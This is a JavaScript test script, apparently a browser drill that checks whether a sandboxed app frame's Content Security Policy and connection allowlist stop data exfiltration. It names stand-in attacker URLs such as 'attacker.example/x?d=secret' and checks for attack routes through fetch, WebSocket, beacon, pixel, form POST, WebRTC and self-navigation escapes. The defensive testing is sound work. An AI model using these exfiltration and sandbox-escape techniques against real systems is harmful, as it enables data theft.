const form = await run('form', { flags: 'allow-forms', wait: 'window.__probe !== undefined' });
// A refused navigation may load nothing, so this waits a fixed time for an arrival.
const FIXED_TIME = 'new Promise((r) => setTimeout(() => r(true), 2000))';
const nav = await run('nav', { wait: FIXED_TIME });
const navNoAllowlist = await run('nav', { wait: 'window.__loads > 1', origin: NO_ALLOWLIST_PORT });
// The same list with one more address: the frame moves there, and through it to another one.
const onWiderAllowlist = { origin: WIDER_ALLOWLIST_PORT };
const navWider = await run('nav', { wait: FIXED_TIME, ...onWiderAllowlist });
const navListed = await run('navlisted', { wait: 'window.__probe !== undefined', ...onWiderAllowlist });
const navListedRedirect = await run('navlistedredirect', { wait: 'window.__loads > 1', ...onWiderAllowlist });
const navListedFrameSrc = await run('navlisted', { wait: FIXED_TIME, origin: FRAME_SRC_SELF_PORT });
const navRedirectFrameSrc = await run('navlistedredirect', { wait: FIXED_TIME, origin: FRAME_SRC_LISTED_PORT });
const rtcDirect = await run('rtcdirect', { wait: 'window.__probe !== undefined' });
const PROBED = 'window.__probe !== undefined';
// With the header, but from a document whose policy lets the attacker's script run.
const rtcBlobHeader = await run('rtcblobnometa', { wait: PROBED });
const rtcSrcdocHeader = await run('rtcsrcdocnometa', { wait: PROBED });
// Without the header, from the real `m3.html`. No script should run, so nothing reports
// back: wait for the attack to open its page, and then as long as a packet needs.
const OPENED = `new Promise((r) => {
  const poll = () => (window.__attacked || window.__loads > 1 ? setTimeout(() => r(true), 1500) : setTimeout(poll, 50));
  poll();
})`;
const onOldBrowser = { origin: NO_ALLOWLIST_PORT };
const rtcBlob = await run('rtcblob', { wait: OPENED, ...onOldBrowser });
const rtcData = await run('rtcdata', { wait: OPENED, ...onOldBrowser });
const rtcSrcdoc = await run('rtcsrcdoc', { wait: OPENED, ...onOldBrowser });
const bundlerSrcdoc = await run('bundlersrcdoc', { wait: PROBED, ...onOldBrowser });
// Without either.
const rtcBlobControl = await run('rtcblobnometa', { wait: PROBED, ...onOldBrowser });
const rtcDataControl = await run('rtcdatanometa', { wait: PROBED, ...onOldBrowser });
const rtcSrcdocControl = await run('rtcsrcdocnometa', { wait: PROBED, ...onOldBrowser });
// R3-353 — the SAME-ORIGIN self-navigation, run against BOTH origins. The
// hardened one must contain the landing document; the baseline one must NOT.
// Running the negative control matters as much as the positive: without it a
// bug that blocked the fetch for some unrelated reason (an aborted request, a
// probe that never ran) would read as containment.
const selfNavHardened = await run('selfnav', { wait: 'window.__probe !== undefined' });
const selfNavBaseline = await run('selfnav', { wait: 'window.__probe !== undefined', origin: BASELINE_PORT });

// The real `index.html`, in a browser without the header. The host's reload is not
// drilled: it only decides whether the app starts again, and not in which document.
const MOVED = 'window.__loads > 1';
const toIndex = await run('toindex', { wait: MOVED, ...onOldBrowser });
const toRoot = await run('toroot', { wait: MOVED, ...onOldBrowser });
const toIndexControl = await run('toindex', { wait: MOVED, origin: BASELINE_PORT });

/**
 * How many packets the UDP socket receives while `doc` runs with neither the
 * `Connection-Allowlist` header nor the `script-src` of the built `m3.html`. Either stops
 * the packets of both kinds of run, so only without them do these checks show what the
 * script of `m3.html` does.
 */
const packetsFrom = async (doc, query) =>
  (await run(`${doc}nometa`, { query, wait: 'window.__probe !== undefined', origin: NO_ALLOWLIST_PORT })).turnPackets;
const rtcPackets = await packetsFrom('rtc', '');
const nestedRtcPackets = await packetsFrom('nestedrtc', 'unattended');
// The control: an attended frame keeps its nested documents, and they have constructors.
const attendedNestedRtcPackets = await packetsFrom('nestedrtc', '');
const attackPackets = {};
for (const name of Object.keys(shadowDocs)) {
  attackPackets[name] = { run: await packetsFrom(name, 'unattended'), control: await packetsFrom(name, '') };
}

const rootsMade = async (query) =>
  (await run('roots', { query, wait: 'window.__probe !== undefined' })).probe?.results.roots?.value;
const unattendedRoots = await rootsMade('unattended');
const attendedRoots = await rootsMade('');

const objectWindows = async (query) =>
  (await run('objects', { query, wait: 'window.__probe !== undefined' })).probe?.results.windows?.value;
const unattendedObjectWindows = await objectWindows('unattended');
const attendedObjectWindows = await objectWindows('');

/** What each origin answers for a path — the rewrite behaviour, R3-353/R3-354. */
const fetchPath = async (origin, pathname) => {
  const page = await browser.newPage();
  const res = await page.goto(`http://127.0.0.1:${origin}${pathname}`).catch(() => null);
  const status = res ? res.status() : 0;
  // Read the POLICY OFF THE RESPONSE HEADERS, not out of the body: the question
  // is whether the ORIGIN attached it, and a document that carries its own
  // `<meta>` would otherwise answer "yes" for the wrong reason.
  const headerPolicy = res ? res.headers()['content-security-policy'] ?? null : null;
  await page.close();
  return { status, headerPolicy };
};
const missingHtmlHardened = await fetchPath(PORT, '/doesnotexist.html');
const missingHtmlBaseline = await fetchPath(BASELINE_PORT, '/doesnotexist.html');
const appRouteHardened = await fetchPath(PORT, '/some/app/route');
// The control that proves the header is doing it: the baseline origin sends none.
const baselineDocOnBaseline = await fetchPath(BASELINE_PORT, '/index.html');

await browser.close();
for (const [s] of servers) s.close();
turn.close();
for (const name of Object.keys({ ...docs, ...docsWithoutMeta }))
  for (const ext of ['html', 'js']) fs.rmSync(join(DIST, `__drill_${name}.${ext}`), { force: true });
fs.rmSync(join(DIST, '__drill_landing.html'), { force: true });

const violated = (r, directive, needle) =>
  (r.probe?.violations ?? []).some((v) => v.directive === directive && v.blocked.includes(needle));
const results = main.probe?.results ?? {};
/** The attack ran on a page of this kind and got a real connection object, so "no packets"
 *  can't mean "the probe never started". */
const ranFrom = (r, protocol) => r.probe?.results?.page === protocol && r.probe.results.gathering === true;
/** The attack opened its page, but no script reported from it and nothing arrived. */
const refusedScript = (r) => r.attacked && r.probe === undefined && r.turnPackets === 0;
/** The policy that the built `m3.html` carries. */
const STRICT_CSP = /<meta\s+http-equiv="Content-Security-Policy"\s+content="([^"]*)"/i.exec(m3)[1];
/** The frame moved, and what it got is `m3.html` with its stub and its own policy. */
const landedHardened = ({ attacked, landed }) =>
  attacked &&
  landed?.path === '/m3.html' &&
  landed.webrtc.startsWith('WebRTC is not available to this app.') &&
  landed.policy === STRICT_CSP;
const checks = [
  ['fetch to an attacker origin is CSP-blocked', violated(main, 'connect-src', 'attacker.example/x?d=secret')],
  ['XHR to an attacker origin is CSP-blocked', violated(main, 'connect-src', 'attacker.example/x')],
  ['WebSocket to an attacker origin is CSP-blocked', violated(main, 'connect-src', 'wss://attacker.example')],
  ['sendBeacon to an attacker origin is CSP-blocked', violated(main, 'connect-src', 'attacker.example/b')],
  ['pixel exfil is CSP-blocked (img-src)', violated(main, 'img-src', 'attacker.example/p.gif')],
  ['nested-frame GET is CSP-blocked (frame-src)', violated(main, 'frame-src', 'attacker.example')],
  [
    'the module CDN is reachable ONLY on its allowlisted paths',
    violated(main, 'connect-src', 'blazingly.io/?d=secret'),
  ],
  [
    'native form POST is CSP-blocked (form-action, isolated from the sandbox flag)',
    violated(form, 'form-action', 'attacker.example/f'),
  ],
  [
    'the brand fonts load from the frame, though no app names them',
    BRAND_FONTS.every((font) => fonts.probe?.results[font]?.value === 1) && fonts.probe.violations.length === 0,
  ],
  ['no attacker request escaped the frame', main.attackerRequests.length === 0 && form.attackerRequests.length === 0],
  // These ran with neither the header nor the `script-src` of the built `m3.html`
  // (`packetsFrom`), where the two scripts of `m3.html` are all that stands between a job and
  // a packet.
  ['with neither, WebRTC sends nothing from the frame', rtcPackets === 0],
  ['with neither, WebRTC sends nothing from a nested document in an unattended run', nestedRtcPackets === 0],
  ['NEGATIVE CONTROL: with neither, a nested document in an attended frame does send', attendedNestedRtcPackets > 0],
  ...Object.entries(attackPackets).flatMap(([name, { run, control }]) => [
    [`with neither, WebRTC sends nothing from an unattended run through ${name}`, run === 0],
    [`NEGATIVE CONTROL: with neither, ${name} in an attended frame does send`, control > 0],
  ]),
  [`an unattended run gets a shadow root only from attachShadow (${unattendedRoots})`, unattendedRoots?.length === 0],
  [
    `NEGATIVE CONTROL: an attended frame gets one in ${attendedRoots?.length} other ways`,
    ['Element#setHTML', 'Document.parseHTML', 'CharacterData#afterHTMLUnsafe', 'cloneNode'].every((name) =>
      attendedRoots?.includes(name),
    ),
  ],
  ['an <object> and an <embed> leave no nested window in an unattended run', unattendedObjectWindows === 0],
  ['NEGATIVE CONTROL: in an attended frame each makes one', attendedObjectWindows === 2],
  // Controls — an M3 app must still BOOT AND RUN.
  ["the frame's own origin stays fetchable ('self' resolves in an opaque origin)", results.fetchSelf?.value === 200],
  ['dependency resolution (/dep_tree/) is allowed', results.fetchDepTree?.ok === true],
  ['an esm.sh address loads', results.fetchEsm?.value === true],
  [
    'an unpkg version range loads through its redirect (redirects=allow)',
    results.fetchUnpkgRange?.value?.ok === true && results.fetchUnpkgRange?.value?.redirected === true,
  ],
  ["the bundler's entry module loads (script-src)", results.entryScript?.loaded === true],
  ['the SDK MessagePort is unaffected (not CSP-governed)', results.messagePort?.value === 'echo:pong:ping'],

  // ── Self-navigation to an outside address (finding C1) ─────────────────────
  // CSP has no say in it. The header does, so the residual is left only where a
  // browser does not know the header.
  ['self-navigation to an outside address makes no request there', nav.outsideRequests === 0],
  [
    'NEGATIVE CONTROL: without the header the request arrives (booked residual, §G1a / C1)',
    navNoAllowlist.outsideRequests > 0,
  ],

  // ── Self-navigation to an address that the header lists ────────────────────
  // The header has no say in what a page there does. The `frame-src` of the page that
  // embeds the frame has to refuse the move.
  [
    'CONTROL: with one more address on the list, a move to an address that is not on it still makes no request',
    navWider.outsideRequests === 0,
  ],
  [
    "OBSERVED, NOT BLOCKED: WebRTC packets leave a page on a listed address (the host's frame-src must not admit it)",
    ranFrom(navListed, 'http:') && navListed.turnPackets > 0,
  ],
  [
    'OBSERVED, NOT BLOCKED: a move to a listed address follows its redirect to an address that is not on the list',
    navListedRedirect.outsideRequests > 0,
  ],
  [
    'a `frame-src` without the listed address refuses the move to it',
    navListedFrameSrc.attacked && navListedFrameSrc.listedRequests === 0 && navListedFrameSrc.turnPackets === 0,
  ],
  [
    'and a `frame-src` refuses the target of the redirect',
    navRedirectFrameSrc.listedRequests > 0 && navRedirectFrameSrc.outsideRequests === 0,
  ],

  // ── WebRTC ─────────────────────────────────────────────────────────────────
  [
    'an app that calls RTCPeerConnection gets the error that says what to do',
    /^WebRTC is not available to this app\./.test(rtcDirect.probe?.results?.error ?? ''),
  ],
  ['and no packet leaves', rtcDirect.turnPackets === 0],
  [
    'with the header, no WebRTC packet leaves a `blob:` page that the frame moved itself to',
    ranFrom(rtcBlobHeader, 'blob:') && rtcBlobHeader.turnPackets === 0,
  ],
  [
    'with the header, no WebRTC packet leaves a `srcdoc` child frame',
    ranFrom(rtcSrcdocHeader, 'about:') && rtcSrcdocHeader.turnPackets === 0,
  ],
  ['without the header, a `blob:` page runs no script and sends no packet', refusedScript(rtcBlob)],
  ['without the header, a `data:` page runs no script and sends no packet', refusedScript(rtcData)],
  ['without the header, a `srcdoc` frame runs no script and sends no packet', refusedScript(rtcSrcdoc)],
  ['the bundler starts in the document that the server sent', main.initialized],
  [
    'and does not start in a `srcdoc` frame, where the app would be its host',
    bundlerSrcdoc.probe !== undefined && bundlerSrcdoc.probe.results.bundlerStarted === undefined,
  ],
  [
    'NEGATIVE CONTROL: with neither, packets leave the `blob:` page',
    ranFrom(rtcBlobControl, 'blob:') && rtcBlobControl.turnPackets > 0,
  ],
  [
    'NEGATIVE CONTROL: with neither, packets leave the `data:` page',
    ranFrom(rtcDataControl, 'data:') && rtcDataControl.turnPackets > 0,
  ],
  [
    'NEGATIVE CONTROL: with neither, packets leave the `srcdoc` frame',
    ranFrom(rtcSrcdocControl, 'about:') && rtcSrcdocControl.turnPackets > 0,
  ],

  // ── R3-353: the containment survives a SAME-ORIGIN self-navigation ─────────
  // The finding: the M3 policy travelled with the birth URL, so re-birthing at
  // any other path on the same origin restored unrestricted `connect-src`. The
  // landing document deliberately carries NO policy of its own, so a refusal
  // here can only have come from the origin.
  [
    'after a same-origin self-navigation, egress is STILL contained (hardened origin)',
    selfNavHardened.probe?.results?.landingBlocked === true,
  ],
  [
    'the landing document carries NO policy of its own — the ORIGIN contained it',
    selfNavHardened.probe?.results?.landingHasOwnPolicy === false,
  ],
  [
    'NEGATIVE CONTROL: the same navigation on a policy-free origin is NOT contained',
    selfNavBaseline.probe?.results?.landingBlocked === false &&
      selfNavBaseline.probe?.results?.landingHasOwnPolicy === false,
  ],
  [
    'NEGATIVE CONTROL: and the attacker request DOES leave the frame there',
    selfNavBaseline.attackerRequests.some((u) => u.includes('/exfil')),
  ],
  [
    'no attacker request escaped the hardened origin after self-navigation',
    !selfNavHardened.attackerRequests.some((u) => u.includes('/exfil')),
  ],
  [
    'the hardened origin resolves an app route to a document that carries the policy',
    appRouteHardened.status === 200 && appRouteHardened.headerPolicy === HARDENED_CSP,
  ],
  ['a frame that moves itself to `/index.html` there is redirected to the hardened document', landedHardened(toIndex)],
  ['and so is one that moves itself to `/`', landedHardened(toRoot)],
  [
    'NEGATIVE CONTROL: on the baseline origin it gets `index.html`, where WebRTC works',
    toIndexControl.landed?.path === '/index.html' && toIndexControl.landed.webrtc === 'works',
  ],
  [
    'NEGATIVE CONTROL: a document of the baseline origin carries no policy',
    baselineDocOnBaseline.status === 200 && baselineDocOnBaseline.headerPolicy === null,
  ],
  // ── R3-354: a missing document 404s instead of being fabricated ────────────
  ['an unknown *.html 404s on the hardened origin (no fabricated document)', missingHtmlHardened.status === 404],
  ['an unknown *.html 404s on the baseline origin too', missingHtmlBaseline.status === 404],
];

let failed = 0;
for (const [label, ok] of checks) {
  if (!ok) failed++;
  console.log(`${ok ? '✅' : '❌'} ${label}`);
}
if (failed) {
  console.error(
    `\n${failed} check(s) failed. Raw:\n${JSON.stringify(
      {
        main,
        form,
        nav,
        navNoAllowlist,
        navWider,
        navListed,
        navListedRedirect,
        navListedFrameSrc,
        navRedirectFrameSrc,
        rtcDirect,
        rtcBlobHeader,
        rtcSrcdocHeader,
        rtcBlob,
        rtcData,
        rtcSrcdoc,
        bundlerSrcdoc,
        rtcBlobControl,
        rtcDataControl,
        rtcSrcdocControl,
        selfNavHardened,
        selfNavBaseline,
        missingHtmlHardened,
        missingHtmlBaseline,
        appRouteHardened,
        toIndex,
        toRoot,
        toIndexControl,
        baselineDocOnBaseline,
      },
      null,
      2,
    )}`,
  );
  process.exit(1);
}
console.log(`\n✅ M3 CSP drill passed — ${checks.length} checks.`);
